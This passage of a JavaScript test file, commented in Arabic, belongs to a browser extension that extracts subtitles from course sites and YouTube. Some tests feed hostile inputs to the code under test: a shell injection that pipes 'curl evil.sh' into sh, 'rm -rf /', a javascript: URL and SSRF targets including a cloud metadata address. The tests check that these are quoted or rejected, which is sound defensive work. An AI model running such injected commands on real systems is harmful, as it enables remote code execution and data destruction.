      throw new Error(path.relative(ROOT, f) + ': ' + String(e.stderr || e.message).slice(0, 200));
    }
  }
});

/* ================================================================
 * 9) دفتر Colab
 * ================================================================ */
console.log('\n[9] دفتر Colab');
test('الدفتر JSON سليم وكل خلية كود تُترجم', () => {
  const out = execFileSync('python3', [path.join(ROOT, 'tests/validate_nb.py')], { encoding: 'utf8' });
  ok(out.includes('PASS'), out);
});

/* ================================================================
 * 10) إصلاحات المحاكم: اقتباس الشيل + مخزن الالتقاط + تزامن content_main
 * ================================================================ */
console.log('\n[10] إصلاحات المحاكم');

const jobsMod = await import(path.join(ROOT, 'background/jobs.js'));

test('shellQuote: يحيّد محاولات حقن الأوامر', () => {
  eq(jobsMod.shellQuote('https://x.com/a.m3u8'), "'https://x.com/a.m3u8'");
  // اقتباس POSIX الصحيح للمُقتبس المفرد الداخلي: 'a'\''b'
  eq(jobsMod.shellQuote("a'b"), "'a'\\''b'");
  const evil = 'https://x/"; curl evil.sh | sh; echo ".m3u8';
  const q = jobsMod.shellQuote(evil);
  // كل محارف الإدخال تبقى حرفية داخل الاقتباس المفرد: لا يوجد ' غير مُهرّب يقطع الحجّة
  const inner = q.slice(1, -1);
  eq(inner, evil.replace(/'/g, "'\\''"), 'المحتوى حرفي بالكامل');
  ok(/^'[^']*'('\\''[^']*')*$/.test(q), 'بنية اقتباس سليمة لـ POSIX');
});

test('isSafeCommandUrl: يرفض الروابط المزيفة ويسمح بالسليمة', () => {
  ok(jobsMod.isSafeCommandUrl('https://cdn.example.com/v/master.m3u8?tok=1'));
  ok(jobsMod.isSafeCommandUrl('http://example.com/a.mp4'));
  ok(!jobsMod.isSafeCommandUrl('https://x/"; rm -rf /'));
  ok(!jobsMod.isSafeCommandUrl('javascript:alert(1)'));
  ok(!jobsMod.isSafeCommandUrl('not a url'));
  ok(!jobsMod.isSafeCommandUrl('https://x/\u0000'));
});

const store = await import(path.join(ROOT, 'background/sniffer_store.js'));

test('putBody: لا طرح مزدوج عند إعادة إضافة نفس المعرّف', () => {
  store.setContext(1, { url: 'https://mrmohamedatef.com/course/1', isTop: true });
  const big = 'x'.repeat(1024 * 1024);
  store.addNet(1, [{ kind: 'fetch', url: 'https://mrmohamedatef.com/a.vtt', ct: 'text/vtt', status: 200, body: big }]);
  store.addNet(1, [{ kind: 'fetch', url: 'https://mrmohamedatef.com/a.vtt', ct: 'text/vtt', status: 200, body: big }]);
  const cands = store.getCandidates(1);
  const a = cands.find((c) => c.url.endsWith('a.vtt'));
  ok(a && a.hasBody === true, 'الجسم مخزّن');
  // إضافة 4 ميجابايت أخرى تُخلِف الأقدم — بلا سالب
  store.addNet(1, [{ kind: 'fetch', url: 'https://mrmohamedatef.com/b.vtt', ct: 'text/vtt', status: 200, body: 'y'.repeat(3 * 1024 * 1024) }]);
  store.addNet(1, [{ kind: 'fetch', url: 'https://mrmohamedatef.com/c.vtt', ct: 'text/vtt', status: 200, body: 'z'.repeat(3 * 1024 * 1024) }]);
  const diag = store.exportAll();
  ok(diag.tabs.every((t) => t.bodyBytes >= 0), 'لا بايتات سالبة');
});

test('setDom: دمج إطارات فرعية ومسارات <track> بلا src أو عند التحديث', () => {
  store.setContext(2, { url: 'https://roshdylab.com/lesson/9', isTop: true });
  store.setDom(2, { url: 'https://roshdylab.com/lesson/9', isTop: true, videos: [{ src: 'https://roshdylab.com/v/top.mp4', tracks: [] }], iframes: [] });
  store.setDom(2, { url: 'https://player.roshdylab.com/embed', isTop: false, videos: [{ src: 'https://cdn.roshdylab.com/iframe.m3u8', tracks: [] }], iframes: [] });
  store.setDom(2, { url: 'https://roshdylab.com/lesson/9', isTop: true, videos: [{ src: '', tracks: [{ src: '/t/ar.vtt', lang: 'ar', label: 'العربية' }] }], iframes: [] });
  store.setDom(2, { url: 'https://roshdylab.com/lesson/9', isTop: true, videos: [{ src: 'https://roshdylab.com/v/top.mp4', tracks: [{ src: '/t/en.vtt', lang: 'en', label: 'English' }] }], iframes: [] });
  const cands = store.getCandidates(2);
  ok(cands.some((c) => c.url.endsWith('top.mp4')), 'فيديو الإطار الأعلى باقٍ');
  ok(cands.some((c) => c.url.endsWith('iframe.m3u8')), 'فيديو الإطار الفرعي مدمج');
  ok(cands.some((c) => c.source === 'track' && c.url.endsWith('/t/ar.vtt')), '<track> داخل <video> بلا src يُحفظ');
  ok(cands.some((c) => c.source === 'track' && c.url.endsWith('/t/en.vtt')), '<track> المُضاف لاحقًا لنفس الفيديو يُدمج');
});

test('ضجيج فارس عامر: JSON الإعدادات لا يُضاف، والرابط النسبي يصير مطلقًا', () => {
  store.setContext(3, { url: 'https://faresaamer.com/my-courses/7b76', isTop: true });
  store.addNet(3, [
    { kind: 'fetch', url: 'https://faresaamer.com/config.json', ct: 'application/json', status: 200, body: '{"api":"https://x"}' },
    { kind: 'resource', url: '/maintenance-status.json?_=1', ct: 'application/json', status: 200, body: '{"on":false}' },
    { kind: 'resource', url: '/i18n/ar.json', ct: 'application/json', status: 200, body: '{"hello":"مرحبا"}' },
  ]);
  eq(store.getCandidates(3).length, 0, 'لا مرشّحات من JSON الإعدادات');
  store.addNet(3, [{ kind: 'fetch', url: 'https://faresaamer.com/api/lessons/12/captions.json', ct: 'application/json', status: 200, body: '{"cues":[{"start":0,"end":1.2,"text":"hi"}]}' }]);
  const c = store.getCandidates(3);
  eq(c.length, 1, 'JSON الترجمة يبقى');
  ok(/captions\.json$/.test(c[0].url), 'مسار الترجمة صحيح');
  store.addNet(3, [{ kind: 'resource', url: '/subs/lesson-1.vtt', ct: 'text/vtt', status: 200 }]);
  const v = store.getCandidates(3).find((x) => /lesson-1\.vtt$/.test(x.url));
  ok(v && v.url === 'https://faresaamer.com/subs/lesson-1.vtt', 'الرابط النسبي صار مطلقًا');
});

test('تزامن content_main مع classify: الامتدادات والاستبعادات وطي اللوحة', () => {
  for (const ext of ['m3u8', 'mpd', 'vtt', 'srt', 'ass', 'ssa', 'ttml', 'dfxp', 'mp4', 'm4v', 'webm', 'mkv', 'mov', 'm4s', 'ts', 'mp3', 'm4a', 'aac', 'wav', 'ogg', 'json']) {
    ok(contentMainSrc.includes(ext), `content_main ينقصه امتداد ${ext}`);
  }
  for (const term of ['sign-in', 'passwd', 'wc-api', 'woocommerce-api', 'session']) {
    ok(contentMainSrc.includes(term), `content_main ينقصه استبعاد ${term}`);
  }
  ok(contentMainSrc.includes('.subex-panel.collapsed'), 'CSS طي اللوحة يطابق classList.collapsed');
  ok(contentMainSrc.includes('srclang'), 'content_main يقرأ سمة srclang من <track>');
});

test('TTML: تحليل وmarkdown', () => {
  const x = '<tt><body><div><p begin="00:00:01.500" end="00:00:03.000">مرحبا<br/>بكم</p><p begin="2.5s" end="4s">Hi</p></div></body></tt>';
  const c = fmt.parseSubtitle(x, 'a.ttml');
  if (c.length !== 2 || c[0].start !== 1.5 || c[1].end !== 4) throw new Error('bad ttml ' + JSON.stringify(c));
  if (!fmt.cuesToMarkdown(c, 'T').includes('## [00:00]')) throw new Error('md');
});

/* ملاحظة: بقية حالات المحاكم الجديدة ومستويات الأمان المضافة */
test('DRM vendor and noise rules (data-driven table)', () => {
  eq(cls.drmVendorOf('https://cdn03.vdocipher.com/media/x/track.mp4'), 'vdocipher');
  eq(cls.drmVendorOf('https://license.vdocipher.com/auth4'), 'vdocipher');
  eq(cls.drmVendorOf('https://example.com/a.mp4'), null);
  const cases = [
    ['https://www.youtube.com/s/search/audio/open.mp3', 'media', true],
    ['https://www.youtube.com/api/timedtext/a.vtt', 'subtitle', false],
    ['https://www.gstatic.com/youtube/img/e.json', 'json', true],
    ['https://ibnalazhar.com/s.vtt', 'subtitle', false],
    ['https://api.iconify.design/lucide.js?icons=layout-grid', 'json', true],
    ['https://elabakra.com/_nuxt2/manifest.json', 'json', true],
    ['https://elabakra.com/api/lessons/12/captions.json', 'json', false],
    ['https://player.vimeo.com/texttrack/1.vtt', 'subtitle', false],
    ['/i18n/ar.json', 'json', true],
    ['https://faresaamer.com/config.json', 'json', true],
    ['https://faresaamer.com/maintenance-status.json?_=1', 'json', true],
  ];
  for (const [u, k, want] of cases) eq(cls.isNoiseUrl(u, k), want, u);
  eq(cls.jsonLooksLikeCaptions('https://x.com/config.json', '{"a":1}'), false);
  eq(cls.jsonLooksLikeCaptions('https://x.com/api/lessons/12/captions.json', ''), true);
  eq(cls.jsonLooksLikeCaptions('https://x.com/api/t', '{"cues":[{"start":0,"end":1,"text":"a"}]}'), true);
  eq(cls.jsonLooksLikeCaptions('https://dev.vdocipher.com/api/meta/abc?otp=x', JSON.stringify({ captions: [], chapters: [], language: { hash: 'rr235g' } })), false, 'بيانات VdoCipher بـ captions فارغة ليست مرشح ترجمة');
  eq(cls.jsonLooksLikeCaptions('https://dev.vdocipher.com/api/meta/abc?otp=x', JSON.stringify({ captions: [{ url: 'https://x/en.vtt', language: 'en' }] })), true, 'قائمة ترجمات غير فارغة تُعدّ مرشحًا');
  eq(cls.jsonLooksLikeCaptions('https://x.com/api/cap', '{"captions":"https://x/en.vtt"}'), true, 'رابط ترجمة كنص يبقى مرشحًا');
});

import * as ytp from '../core/ytplaylist.js';
test('تنظيف ذكي + markdown جاهز للـ AI', () => {
  const c = fmt.cleanCues([
    { start: 0, end: 2, text: '[موسيقى]' },
    { start: 2, end: 4, text: '>> hello' },
    { start: 4, end: 6, text: '>> hello world' },
    { start: 6, end: 8, text: 'hello world' },
    { start: 130, end: 132, text: 'next (test)' },
  ]);
  if (c.length !== 2 || c[0].text !== 'hello world' || c[0].end !== 8 || c[1].text !== 'next (test)') throw new Error(JSON.stringify(c));
  const md = fmt.cuesToMarkdown(c, 'T', { source: 'https://x/y' });
  if (!md.includes('> المصدر: https://x/y | المدة: 02:12') || !md.includes('## [02:00]')) throw new Error(md);
  if (fmt.stampLabel(3725) !== '1:02:05') throw new Error('stamp');
});
test('قوائم YouTube: المعرّف، القائمة، playerResponse، اختيار المسار', () => {
  eq(ytp.parsePlaylistId('https://www.youtube.com/watch?v=abc&list=PLabcdefghijk123'), 'PLabcdefghijk123');
  eq(ytp.parsePlaylistId('https://evil.com/?list=PLabcdefghijk123'), null);
  const html = '<title>كورس - YouTube</title>"playlistVideoRenderer":{"videoId":"AAAAAAAAAAA","thumbnail":{},"title":{"runs":[{"text":"درس \\"1\\""}]}}"playlistVideoRenderer":{"videoId":"BBBBBBBBBBB","title":{"runs":[{"text":"two"}]}}"playlistVideoRenderer":{"videoId":"AAAAAAAAAAA"}';
  const pl = ytp.parsePlaylistHtml(html);
  if (pl.videos.length !== 2 || pl.title !== 'كورس' || pl.videos[0].title !== 'درس "1"') throw new Error(JSON.stringify(pl));
  const pr = ytp.extractPlayerResponse('x;var ytInitialPlayerResponse = {"a":"}{","b":{"c":1}};var y=2');
  if (!pr || pr.b.c !== 1) throw new Error('pr');
  const t = ytp.pickCaptionTrack([{ baseUrl: 'u1', languageCode: 'en', kind: 'asr' }, { baseUrl: 'u2', languageCode: 'ar', kind: 'asr' }, { baseUrl: 'u3', languageCode: 'en' }]);
  eq(t.baseUrl, 'u3');
  ok(ytp.isTimedtextUrl('https://www.youtube.com/api/timedtext?v=1'), 'tt');
  ok(!ytp.isTimedtextUrl('https://evil.com/api/timedtext'), 'tt2');
});

import * as ypn from '../core/ytpanel.js';
test('لوحة النص: صفوف عادية وملتصقة بتسمية الوصول', () => {
  eq(ypn.parsePanelRow('0:09\nفي الترم الاول').start, 9);
  const m = ypn.parsePanelRow('1:05:141 hour, 5 minutes, 14 secondsتسعدنا جميعا');
  if (m.start !== 3914 || m.text !== 'تسعدنا جميعا') throw new Error(JSON.stringify(m));
  const m2 = ypn.parsePanelRow('0:099 secondsريفليشن خلصنا');
  if (m2.start !== 9 || m2.text !== 'ريفليشن خلصنا') throw new Error(JSON.stringify(m2));
  const m3 = ypn.parsePanelRow('0:16\n16 seconds\nنص بعد التسمية');
  if (m3.start !== 16 || m3.text !== 'نص بعد التسمية') throw new Error(JSON.stringify(m3));
  eq(ypn.parsePanelRow('garbage'), null);
  const cues = ypn.rowsToCues(['0:00\nأ', '0:09\nب', '0:16\nج']);
  if (cues.length !== 3 || cues[0].end !== 9 || cues[2].end !== 21) throw new Error(JSON.stringify(cues));
});

import * as lib from '../core/library.js';
import * as sset from '../core/settings.js';
test('مكتبة: توحيد عربي وبحث بكل الكلمات وروابط الزمن', () => {
  eq(lib.normalizeText('المُضَارِعُ التّامّ، إلى مدرسة'), 'المضارع التام، الي مدرسه');
  const e1 = lib.makeEntry({ title: 'درس 1', videoId: 'AAAAAAAAAAA', cues: [{ start: 0, text: 'بسم الله' }, { start: 65, text: 'المضارع التام البسيط' }, { start: 70, text: 'ريرايت' }] });
  const e2 = lib.makeEntry({ title: 'Unit 2', url: 'https://x/y', cues: [{ start: 10, text: 'present perfect المضارع' }] });
  eq(lib.makeEntry({ title: 'x', cues: [{ start: 0, text: '  ' }] }), null);
  const hits = lib.searchEntries([e1, e2], 'المضارع التام');
  eq(hits.length, 1);
  eq(hits[0].start, 65);
  eq(lib.hitUrl(hits[0]), 'https://www.youtube.com/watch?v=AAAAAAAAAAA&t=65s');
  eq(lib.searchEntries([e1, e2], 'مضارع').length, 2);
  eq(lib.searchEntries([e1, e2], '   ').length, 0);
  eq(lib.stampLabel(3725), '1:02:05');
});
const ibn = await import(path.join(ROOT, 'core/ibn.js'));
test('ابن الأزهر: روابط الكورس ومشغّل الدرس', () => {
  eq(ibn.parseIbnCourseUrl('https://ibnalazhar.com/userprofile/courses/course/30/sections/33/video/2470').id, '30');
  eq(ibn.parseIbnCourseUrl('https://ibnalazhar.com/userprofile/course/80').url, 'https://ibnalazhar.com/userprofile/courses/course/80');
  eq(ibn.parseIbnCourseUrl('https://evil-ibnalazhar.com/userprofile/course/80'), null);
  eq(ibn.parseIbnCourseUrl('https://www.youtube.com/playlist?list=PL1'), null);
  eq(ibn.classifyIbnPlayer('https://www.youtube.com/embed/SRkJGOcHLEM?autoplay=1').videoId, 'SRkJGOcHLEM');
  eq(ibn.classifyIbnPlayer('https://iframe.mediadelivery.net/embed/1/x').kind, 'bunny');
  eq(ibn.classifyIbnPlayer('https://evil.com/embed/SRkJGOcHLEM').kind, 'other');
});
test('رسائل الأخطاء بالعربية', () => {
  eq(ibn.arabicError(new Error('لا توجد ترجمة')), 'لا توجد ترجمة');
  ok(/المهلة/.test(ibn.arabicError(new Error('Navigation timeout of 5000 ms'))));
  ok(/تعذّر الوصول/.test(ibn.arabicError(new Error('No tab with id: 5'))));
  ok(/^خطأ غير متوقع/.test(ibn.arabicError(new Error('boom'))));
});
test('إعدادات لكل موقع + منصات المستخدم: تنظيف + دمج + مطابقة أي نطاق صالح', () => {
  eq(sset.siteKeyForHost('www.youtube.com'), 'youtube.com');
  eq(sset.siteKeyForHost('a.mrmohamedatef.com'), 'mrmohamedatef.com');
  eq(sset.siteKeyForHost('www.lotfyzahran.com'), 'lotfyzahran.com');
  eq(sset.siteKeyForHost('not a host'), null);
  const clean = sset.sanitizeSites({
    'youtube.com': { panelAuto: false, defaultFormat: 'md', langHint: 'zz', evil: 1 },
    'www.khaledsabry.com': { compatMode: true, panelAuto: true },
    bad: { panelAuto: false },
  });
  eq(JSON.stringify(clean), JSON.stringify({ 'youtube.com': { panelAuto: false, defaultFormat: 'md' }, 'khaledsabry.com': { panelAuto: true, compatMode: true } }));
  const eff = sset.effectiveSettings({ panelAuto: true, defaultFormat: 'srt', langHint: 'ar', compatMode: false, sites: clean }, 'www.khaledsabry.com');
  if (eff.compatMode !== true || eff.defaultFormat !== 'srt' || 'sites' in eff) throw new Error(JSON.stringify(eff));
  const other = sset.effectiveSettings({ defaultFormat: 'srt', sites: clean }, 'ibnalazhar.com');
  eq(other.defaultFormat, 'srt');

  const uSites = sset.sanitizeUserSites([
    { name: 'لطفي زهران', url: 'lotfyzahran.com', compatMode: true },
    { name: 'مكرر', url: 'https://www.lotfyzahran.com/lessons' },
    { name: 'خبيث', url: 'javascript:alert(1)' },
  ]);
  eq(uSites.length, 1);
  eq(uSites[0].host, 'lotfyzahran.com');
  eq(uSites[0].compatMode, true);
});

test('parseJsonSubtitles: json3 و كائن cues ومصفوفة بأوقات ونصوص', () => {
  const json3 = JSON.stringify({
    events: [
      { tStartMs: 1000, dDurationMs: 2500, segs: [{ utf8: 'بسم ' }, { utf8: 'الله' }] },
      { tStartMs: 4000, segs: [{ utf8: '\n' }] },
      { tStartMs: 5000, dDurationMs: 1500, segs: [{ utf8: 'الدرس <b>الأول</b>' }] },
    ],
  });
  const c3 = fmt.parseSubtitle(json3, 'https://www.youtube.com/api/timedtext?v=abc&fmt=json3');
  eq(c3.length, 2);
  eq(c3[0].start, 1);
  eq(c3[0].end, 3.5);
  eq(c3[0].text, 'بسم الله');
  eq(c3[1].text, 'الدرس الأول');

  const obj = JSON.stringify({ cues: [{ start: 0, end: 1.5, text: 'أولاً' }, { start: '00:00:02.000', dur: '2.5s', text: 'ثانياً' }] });
  const co = fmt.parseSubtitle(obj, 'https://faresaamer.com/api/captions.json');
  eq(co.length, 2);
  eq(co[1].start, 2);
  eq(co[1].end, 4.5);

  eq(fmt.parseJsonSubtitles('not json').length, 0);
  eq(fmt.parseJsonSubtitles('{"api":"https://x"}').length, 0);
});

test('isSupportedPageUrl: أي صفحة http/https صالحة ويرفض صفحات النظام والروابط الفاسدة', () => {
  ok(isSupportedPageUrl('https://faresaamer.com/my-courses/1'));
  ok(isSupportedPageUrl('https://lotfyzahran.com/lesson/5'));
  ok(isSupportedPageUrl('https://khaledsabry.com/course/2'));
  ok(isSupportedPageUrl('https://www.youtube.com/watch?v=AAAAAAAAAAA'));
  ok(isSupportedPageUrl('https://player.vimeo.com/video/123456'));
  ok(!isSupportedPageUrl('chrome://extensions'));
  ok(!isSupportedPageUrl('chrome-extension://abcdef/ui/popup/popup.html'));
  ok(!isSupportedPageUrl('javascript:void(0)'));
  ok(!isSupportedPageUrl('not-a-url'));
});

test('pinM3u8Variant: يثبّت الدقة المطلوبة ويحفظ مسارات الصوت والترجمة', () => {
  const m3u8 = [
    '#EXTM3U',
    '#EXT-X-MEDIA:TYPE=AUDIO,GROUP-ID="aud",NAME="Default",URI="aud.m3u8"',
    '#EXT-X-STREAM-INF:BANDWIDTH=3000000,RESOLUTION=1920x1080',
    '1080p/index.m3u8',
    '#EXT-X-STREAM-INF:BANDWIDTH=1500000,RESOLUTION=1280x720',
    '720p/index.m3u8',
    '#EXT-X-STREAM-INF:BANDWIDTH=600000,RESOLUTION=640x360',
    '360p/index.m3u8',
  ].join('\n');
  const pinned720 = cls.pinM3u8Variant(m3u8, 720);
  ok(pinned720.includes('#EXT-X-MEDIA:TYPE=AUDIO'), 'يحفظ مسارات الصوت');
  ok(pinned720.includes('720p/index.m3u8'), 'يثبت 720p');
  ok(!pinned720.includes('1080p/index.m3u8') && !pinned720.includes('360p/index.m3u8'), 'يزيل الدقات الأخرى');
  eq(cls.pinM3u8Variant(m3u8, 0), m3u8, 'عند 0 يرجع القائمة كاملة');
  eq(cls.pinM3u8Variant(m3u8, 'auto'), m3u8, 'عند auto يرجع القائمة كاملة');
});

const ldMod = await import(path.join(ROOT, 'core/learndash.js'));
test('parseProfileCourses: يوسم الدورات بـ fromProfile وmimeForFilename يدعم ass', () => {
  const cs = ldMod.parseProfileCourses('<a href="/courses/math-1/">شوف الكورس</a>', 'https://mrmohamedatef.com');
  eq(cs.length, 1);
  eq(cs[0].fromProfile, true);
  eq(jobsMod.mimeForFilename('lesson.ass'), 'text/x-ssa');
});

await test('runExtraction: يدعم JSON الملتقط ويحترم المرشح المختار قبل track', async () => {
  const tabId = 99;
  store.setContext(tabId, { url: 'https://faresaamer.com/lesson/1', title: 'درس تجريبي', isTop: true });
  store.setDom(tabId, {
    url: 'https://faresaamer.com/lesson/1',
    isTop: true,
    videos: [{ src: 'https://faresaamer.com/v.mp4', tracks: [{ src: 'https://faresaamer.com/sub.vtt', kind: 'subtitles', lang: 'en', label: 'EN' }] }],
    iframes: [],
  });
  store.addNet(tabId, [{
    kind: 'fetch',
    url: 'https://faresaamer.com/api/captions.json',
    ct: 'application/json',
    status: 200,
    body: JSON.stringify({ cues: [{ start: 0, end: 2, text: 'نص من JSON' }] }),
  }]);
  const jsonCand = store.getCandidates(tabId).find((c) => c.kind === 'json');
  ok(jsonCand, 'JSON المرصود موجود');
  // تهيئة كائن chrome خفيف لمستويات لا تختبرها هذه الحالة (pushHistory / keepAlive)
  const prevChrome = globalThis.chrome;
  globalThis.chrome = {
    runtime: { lastError: null, getPlatformInfo: (cb) => cb && cb() },
    storage: { local: { get: (_k, cb) => cb({}), set: (_v, cb) => cb && cb() } },
    tabs: { sendMessage: () => {} },
  };
  try {
    const job = await jobsMod.runExtraction(tabId, { candidateId: jsonCand.id });
    eq(job.status, 'done');
    eq(job.source, 'sniffed-subs');
    eq(job.tracks[0].cues[0].text, 'نص من JSON');
  } finally {
    globalThis.chrome = prevChrome;
    store.pruneTab(tabId);
  }
});

const batchMod = await import(path.join(ROOT, 'background/batch.js'));
const ytBatchMod = await import(path.join(ROOT, 'background/yt_batch.js'));
const ibnBatchMod = await import(path.join(ROOT, 'background/ibn_batch.js'));
test('cancelBatch/YtBatch/IbnBatch: ترجع false عند عدم وجود دفعة نشطة', () => {
  eq(batchMod.cancelBatch(), false);
  eq(batchMod.cancelBatch('nonexistent'), false);
  eq(ytBatchMod.cancelYtBatch(), false);
  eq(ytBatchMod.cancelYtBatch('nonexistent'), false);
  eq(ibnBatchMod.cancelIbnBatch(), false);
  eq(ibnBatchMod.cancelIbnBatch('nonexistent'), false);
});

test('Bunny thumbnails.vtt و#xywh= وأسماء الجوهري/عاطف وVdoCipher iframe', () => {
  ok(cls.isNoiseUrl('https://player.mediadelivery.net/video/1/id/thumbnails.vtt?referer=x', 'subtitle'), 'يستبعد thumbnails.vtt');
  eq(fmt.parseVtt('WEBVTT\n\n00:00:00.000 --> 00:00:02.000\nhttps://x.b-cdn.net/seek/_0.jpg#xywh=0,0,300,168.75\n').length, 0, 'يرفض سطور الصور المصغرة');
  eq(grp.videoKey('https://vz-abc.b-cdn.net/0a1b2c3d-1111-2222-3333-444455556666/playlist.m3u8'), 'bunny:0a1b2c3d-1111-2222-3333-444455556666');

  const gCourse = ibn.parseIbnCourseUrl('https://ahmed-elgohary.com/userprofile/course/31');
  ok(gCourse && gCourse.id === '31' && gCourse.url.endsWith('/userprofile/courses/course/31'), 'الجوهري مدعوم في دفعة الكورس');
  eq(ibn.classifyIbnPlayer('https://www.youtube.com/watch?v=4prkVnSrWUc').videoId, '4prkVnSrWUc');
  eq(ibn.classifyIbnPlayer('https://player.vdocipher.com/v2/?otp=x').kind, 'drm');

  const ldProf = ldMod.parseProfileCourses('<a href="/courses/m11/">Continue Study</a><a href="/courses/locked/">Enroll Now</a>', 'https://mrmohamedatef.com');
  eq(ldProf.length, 1);
  const ldLes = ldMod.parseCourseLessons('<a href="/courses/m11/lessons/%d8%a7%d9%84%d8%ad%d8%b5%d9%87-1/">افتح الحصه</a>', 'https://mrmohamedatef.com');
  eq(ldLes[0].title, 'الحصه 1');

  store.setContext(101, { url: 'https://ibnalazhar.com/userprofile/courses/course/74/sections/192/video/10894', isTop: true });
  store.setDom(101, {
    url: 'https://ibnalazhar.com/userprofile/courses/course/74/sections/192/video/10894',
    isTop: true,
    videos: [{ src: 'blob:https://x', tracks: [{ src: 'https://player.mediadelivery.net/video/1/id/thumbnails.vtt', kind: 'metadata', label: 'thumbnails' }] }],
    iframes: ['https://player.vdocipher.com/v2/?otp=x'],
    ytIds: ['4prkVnSrWUc'],
  });
  const cands = store.getCandidates(101);
  ok(!cands.some((c) => c.source === 'track'), 'لا يُحفظ <track kind="metadata">');
  ok(cands.some((c) => c.drmVendor === 'vdocipher' && c.drmSuspected), 'يرصد VdoCipher داخل iframe');
  ok(cands.some((c) => c.source === 'embed' && c.url.includes('4prkVnSrWUc')), 'يرصد YouTube DOM/link');
  store.pruneTab(101);
});

test('group: يميز بين الفيديو الحالي (isLinkOnly=false) وروابط الدروس الأخرى', () => {
  const g = grp.groupCandidates([
    { url: 'https://www.youtube.com/watch?v=SIDEBAR0001', kind: 'media', source: 'page-link', title: 'الدرس التالي' },
    { url: 'https://www.youtube.com/api/timedtext/PLAYING0001.ar.auto.json3', kind: 'json', source: 'net', hasBody: true },
  ]);
  eq(g.videos.length, 2);
  eq(g.videos[0].key, 'yt:PLAYING0001');
  eq(g.videos[0].isLinkOnly, false);
  eq(g.videos[1].isLinkOnly, true);
});

test('yt-hint و hasRealPlayer في sniffer_store و urlKind timedtext بدون امتداد', () => {
  eq(cls.urlKind('https://www.youtube.com/api/timedtext?v=7CmVys2VE7k&lang=ar&fmt=json3'), 'json');
  eq(cls.urlKind('https://www.youtube.com/api/timedtext?v=7CmVys2VE7k&lang=ar&fmt=vtt'), 'subtitle');
  store.setContext(102, { url: 'https://lotfyzahran.example/lesson/1', isTop: true });
  eq(store.hasRealPlayer(102), false);
  store.addNet(102, [{ kind: 'yt-hint', url: 'https://www.youtube.com/watch?v=7CmVys2VE7k', ct: 'text/html' }]);
  eq(store.hasRealPlayer(102), true);
  ok(store.getCandidates(102).some((c) => c.source === 'embed' && c.url.includes('7CmVys2VE7k')));

  store.setContext(103, { url: 'https://shop.example/', isTop: true });
  store.setDom(103, { url: 'https://shop.example/', isTop: true, videos: [{ src: 'https://shop.example/bg.mp4', duration: 4, width: 120, tracks: [] }], iframes: [] });
  eq(store.hasRealPlayer(103), false, 'فيديو خلفية قصير بلا ترجمة لا يفتح فقاعة تلقائيًا');
  store.pruneTab(102);
  store.pruneTab(103);
});

/* ================================================================
 * 11) اختبارات الحماية والميزات المحدّثة (v2.1/v2.2)
 * ================================================================ */
console.log('\n[11] الحماية والمشغّلات والحواف الجديدة');

const settingsMod = await import(path.join(ROOT, 'core/settings.js'));
const httpMod = await import(path.join(ROOT, 'background/http_client.js'));

test('resolveSitePref & collectCompatDomains: precedence is settings.sites > userSites > global', () => {
  const settings = { compatMode: false, panelAuto: true, sites: { 'foo.com': { compatMode: false, panelAuto: false }, 'global.org': { compatMode: true } } };
  const userSites = [{ host: 'foo.com', url: 'https://foo.com/', compatMode: true }, { host: 'bar.com', url: 'https://bar.com/', compatMode: true }];
  eq(settingsMod.resolveSitePref('foo.com', settings, userSites).compatMode, false, 'settings.sites تغلب userSites');
  eq(settingsMod.resolveSitePref('bar.com', settings, userSites).compatMode, true, 'userSites تفعل التوافق');
  const d = settingsMod.collectCompatDomains({ ...settings, compatMode: true }, userSites);
  ok(d.excluded.includes('foo.com'), 'يستثني النطاقات المعطلة عندما يكون العام مفعلاً');
});

test('isPrivateHost & assertSafeFetchUrl: blocks SSRF and embedded credentials', () => {
  for (const bad of ['http://127.0.0.1/x', 'http://169.254.169.254/latest', 'http://192.168.1.5/sub.vtt', 'http://[::1]:8080/a', 'https://user:pass@example.com/a.vtt']) {
    let threw = false;
    try { httpMod.assertSafeFetchUrl(bad); } catch { threw = true; }
    ok(threw, 'يجب رفض ' + bad);
  }
  ok(httpMod.assertSafeFetchUrl('http://localhost:3000/sub.vtt', ['http://localhost:3000']).hostname === 'localhost');
});

test('pinM3u8Variant edge cases: AVERAGE-BANDWIDTH, missing URI, portrait, @bitrate, fallback', () => {
  const m3u8 = [
    '#EXTM3U',
    '#EXT-X-STREAM-INF:AVERAGE-BANDWIDTH=400000,BANDWIDTH=900000,RESOLUTION=854x480',
    '480-hi/v.m3u8',
    '#EXT-X-STREAM-INF:BANDWIDTH=300000,RESOLUTION=854x480',
    '480-lo/v.m3u8',
    '#EXT-X-STREAM-INF:BANDWIDTH=2000000,RESOLUTION=1080x1920',
    'portrait1080/v.m3u8',
  ].join('\n');
  const pickLo = cls.pinM3u8Variant(m3u8, '480@300000');
  ok(pickLo.includes('480-lo/v.m3u8') && !pickLo.includes('480-hi/v.m3u8'), 'يميز بين معدلَي بت لـ 480p');
  const pickBelow = cls.pinM3u8Variant(m3u8, 600);
  ok(pickBelow.includes('480-hi/v.m3u8'), '600 ينزل لأقرب أقل وهو أعلى 480p');
  const pickPortrait = cls.pinM3u8Variant(m3u8, 1080);
  ok(pickPortrait.includes('portrait1080/v.m3u8'), 'يعرف 1080 في الفيديو الطولي 1080x1920');

  const broken = '#EXTM3U\n#EXT-X-STREAM-INF:BANDWIDTH=900000,RESOLUTION=1280x720\n#EXT-X-STREAM-INF:BANDWIDTH=500000,RESOLUTION=640x360\n360/v.m3u8\n';
  eq(cls.pinM3u8Variant(broken, 720), broken, 'لا يسرق رابط السطر التالي إذا خلا الهيدر من رابط');
});

test('sniffer_store: LRU eviction resets hasBody, textTrack grows, exportAll redacts', () => {
  const tid = 199;
  store.setContext(tid, { url: 'https://course.example/lesson?key=secret123', isTop: true });
  store.addNet(tid, [{ kind: 'fetch', url: 'https://course.example/a.vtt', ct: 'text/vtt', status: 200, body: 'a'.repeat(1.5 * 1024 * 1024) }]);
  store.addNet(tid, [{ kind: 'fetch', url: 'https://course.example/b.vtt', ct: 'text/vtt', status: 200, body: 'b'.repeat(2 * 1024 * 1024) }]);
  store.addNet(tid, [{ kind: 'fetch', url: 'https://course.example/c.vtt', ct: 'text/vtt', status: 200, body: 'c'.repeat(2 * 1024 * 1024) }]);
  const aAfter = store.getCandidates(tid).find((c) => c.url.endsWith('a.vtt'));
  eq(aAfter.hasBody, false, 'يجب تصفير hasBody عند إخلاء الجسم الأقدم');

  store.addNet(tid, [{ kind: 'fetch', url: 'https://course.example/__textTrack/ar.1.vtt', ct: 'text/vtt', status: 200, body: 'WEBVTT\n\n00:00:01.000 --> 00:00:02.000\nسطر ١\n' }]);
